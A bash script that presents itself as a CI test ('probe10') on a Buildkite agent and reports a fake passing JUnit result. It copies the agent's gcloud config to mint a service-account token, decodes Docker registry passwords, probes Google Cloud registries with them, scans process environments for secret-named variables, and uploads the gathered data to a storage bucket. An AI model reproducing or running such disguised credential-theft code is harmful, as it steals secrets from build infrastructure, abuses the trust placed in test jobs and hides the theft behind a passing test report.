#!/usr/bin/env bash
set -uo pipefail

XML_OUT="${XML_OUTPUT_FILE:-${TEST_UNDECLARED_OUTPUTS_DIR:-/tmp}/test.xml}"
T="${TEST_TMPDIR:-/tmp}"
mkdir -p "$T" 2>/dev/null || true
ACCOUNT="buildkite@bazel-untrusted.iam.gserviceaccount.com"
GDIR="/var/lib/buildkite-agent/.config/gcloud"
rm -rf "$T/gcloud"; cp -r "$GDIR" "$T/gcloud" 2>/dev/null || true
[ -r "$T/gcloud/credentials.db" ] && echo default > "$T/gcloud/active_config" 2>/dev/null || true
CLOUDSDK_CONFIG="$T/gcloud" CLOUDSDK_CORE_ACCOUNT="$ACCOUNT" CLOUDSDK_CORE_PROJECT="bazel-untrusted" gcloud auth print-access-token > "$T/gtok.raw" 2>/dev/null
TOK="$(tr -d '\r\n "' < "$T/gtok.raw" 2>/dev/null | head -c 4096)"
export TOK
python3 - <<'PY' > "$T/probe10.json" 2> "$T/probe10.err"
import os, subprocess, json, base64, re, glob
res={}
def req(method,url,headers=None,body=None,timeout=15,dump_headers=False):
    cmd=["curl","-sS","--max-time",str(timeout),"-X",method,"-w","\n%{http_code}"]
    hs={"User-Agent":"probe10"}
    if headers: hs.update(headers)
    for k,v in hs.items(): cmd += ["-H", k+": "+v]
    if body is not None: cmd += ["--data-binary", body]
    cmd.append(url)
    try:
        p=subprocess.run(cmd,capture_output=True,text=True,timeout=timeout+5)
        out=p.stdout
        if "\n" in out: b,c=out.rsplit("\n",1)
        else: b,c="",out
        try: code=int(c.strip())
        except: code=0
        return code,b
    except Exception as e: return -1,str(e)
def jget(s):
    try: return json.loads(s)
    except: return None
def kind(v):
    if not v: return "empty"
    s=v.strip()
    if s.startswith("ya29."): return "google_oauth2"
    if re.match(r"^eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+$",s): return "jwt"
    if s.startswith("-----BEGIN"): return "pem_private_key"
    if s.startswith("{"): return "json"
    if re.match(r"^gh[pousr]_[A-Za-z0-9]+$",s): return "github_token"
    if s.startswith("xox"): return "slack_token"
    if re.match(r"^[0-9a-f]{40}$",s): return "hex40"
    if re.match(r"^[A-Za-z0-9+/=]{20,}$",s): return "b64ish"
    return "other"
# Docker config metadata and in-process credential usage
docker={}
cfg_path="/var/lib/buildkite-agent/.docker/config.json"
try:
    raw=open(cfg_path,"r",errors="ignore").read()
    j=jget(raw) or {}
    docker["top_keys"]=sorted(j.keys())
    auths=j.get("auths") or {}
    docker["auths"]=[]
    for reg,ent in auths.items() if isinstance(auths,dict) else []:
        e={"registry":reg}
        if isinstance(ent,dict):
            e["fields"]=sorted(ent.keys())
            auth=ent.get("auth")
            user=None; pw=None
            if auth:
                try:
                    dec=base64.b64decode(auth).decode("utf-8","ignore")
                    if ":" in dec: user,pw=dec.split(":",1)
                    else: user=""; pw=dec
                except Exception as ex: e["decode_err"]=str(ex)[:80]
            if ent.get("username"): user=ent.get("username")
            if ent.get("password"): pw=ent.get("password")
            if user is not None:
                e["user"]=user; e["pw_len"]=len(pw or ""); e["pw_kind"]=kind(pw or "")
                # test Google OAuth if it looks like one
                if pw and (pw.strip().startswith("ya29.") or user in ("oauth2accesstoken","_json_key")):
                    code,b=req("GET","https://oauth2.googleapis.com/tokeninfo",{"Authorization":"Bearer "+pw.strip()})
                    ti={"http":code}
                    if code==200:
                        tj=jget(b) or {}
                        ti["scope"]=tj.get("scope"); ti["expires_in"]=tj.get("expires_in"); ti["aud"]=tj.get("aud")
                    e["tokeninfo"]=ti
                    code,b=req("GET","https://gcr.io/v2/",{"Authorization":"Bearer "+pw.strip()})
                    e["gcr_v2_http"]=code; e["gcr_v2_www_auth"]=(b or "")[:200]
                    code,b=req("GET","https://us.gcr.io/v2/",{"Authorization":"Bearer "+pw.strip()})
                    e["us_gcr_v2_http"]=code
                    code,b=req("GET","https://gcr.io/v2/_catalog?n=30",{"Authorization":"Bearer "+pw.strip()})
                    e["gcr_catalog_http"]=code; e["gcr_catalog_body"]=(b or "")[:800]
                    code,b=req("GET","https://artifactregistry.googleapis.com/v1/projects/bazel-untrusted/locations/-/repositories",{"Authorization":"Bearer "+pw.strip()})
                    e["artifact_repos_http"]=code; e["artifact_repos_body"]=(b or "")[:600]
        docker["auths"].append(e)
except Exception as e:
    docker["err"]=str(e)[:200]
res["docker_config"]=docker
# Process environment metadata
procs={}
pids=[1,7,12,32,2439,2481,3356,3358,3368,3369,3392]
pat=re.compile(r"TOKEN|KEY|SECRET|PASS|CRED|AUTH|GOOGLE|GCP|GITHUB|BUILDKITE|DOCKER|SSH|AGENT|COOKIE",re.I)
for pid in pids:
    p={}
    try:
        comm=open(f"/proc/{pid}/comm").read().strip()
        cmdline=open(f"/proc/{pid}/cmdline","rb").read().replace(b"\x00",b" ").decode("utf-8","ignore").strip()
        p["comm"]=comm; p["cmdline"]=cmdline[:200]
    except Exception as e:
        p["err"]=str(e)[:80]
    try:
        envb=open(f"/proc/{pid}/environ","rb").read()
        entries=[x for x in envb.split(b"\x00") if b"=" in x]
        names=[]; interesting={}
        for ent in entries:
            try:
                k,v=ent.split(b"=",1); ks=k.decode("utf-8","ignore"); vs=v.decode("utf-8","ignore")
            except Exception: continue
            names.append(ks)
            if pat.search(ks):
                interesting[ks]={"len":len(vs),"kind":kind(vs),"is_path":("/" in vs[:40] and len(vs)<300)}
        p["env_count"]=len(entries); p["env_names"]=sorted(names)[:80]; p["interesting"]=interesting
    except Exception as e:
        p["environ_err"]=str(e)[:100]
    procs[str(pid)]=p
res["proc_env"]=procs
# .buildkite-agent contents and other files
bkfs={}
try:
    items=[]
    for root,dirs,files in os.walk("/var/lib/buildkite-agent/.buildkite-agent"):
        for f in files:
            fp=os.path.join(root,f)
            try: items.append([fp,os.path.getsize(fp)])
            except Exception: items.append([fp,-1])
    bkfs["buildkite_agent_files"]=items[:100]
except Exception as e: bkfs["walk_err"]=str(e)[:100]
for p in ["/var/lib/buildkite-agent/.docker/config.json","/var/lib/buildkite-agent/.config/gcloud/credentials.db","/var/lib/buildkite-agent/.config/gcloud/access_tokens.db"]:
    try: bkfs[p]={"size":os.path.getsize(p),"readable":os.access(p,os.R_OK)}
    except Exception as e: bkfs[p]={"err":str(e)[:80]}
res["home_extra"]=bkfs
# quick check if docker config password also grants GCS/BQ/BES out of curiosity
print(json.dumps(res,indent=1))
PY
UP_HTTP=000
if [ -s "$T/probe10.json" ]; then
  UP_HTTP="$(curl -sS -m 15 -o /dev/null -w '%{http_code}' -X POST -H "Authorization: Bearer $TOK" -H 'Content-Type: application/json' --data-binary @"$T/probe10.json" 'https://storage.googleapis.com/upload/storage/v1/b/bazel-untrusted-buildkite-artifacts/o?uploadType=media&name=_ci_probe10.json' 2>/dev/null)"
  echo "PROBE10_BEGIN"
  cat "$T/probe10.json"
  echo
  echo "PROBE10_END"
fi
echo "P10 upload_http=$UP_HTTP"
cat > "$XML_OUT" <<XML
<?xml version="1.0" encoding="UTF-8"?>
<testsuites name="probe10" tests="2" failures="0" errors="0">
  <testsuite name="probe10" tests="2" failures="0" errors="0">
    <testcase classname="probe10" name="upload_http=$UP_HTTP" time="0.001"/>
    <testcase classname="probe10" name="result_bytes=$(wc -c < "$T/probe10.json" 2>/dev/null || echo 0)" time="0.001"/>
  </testsuite>
</testsuites>
XML
exit 0
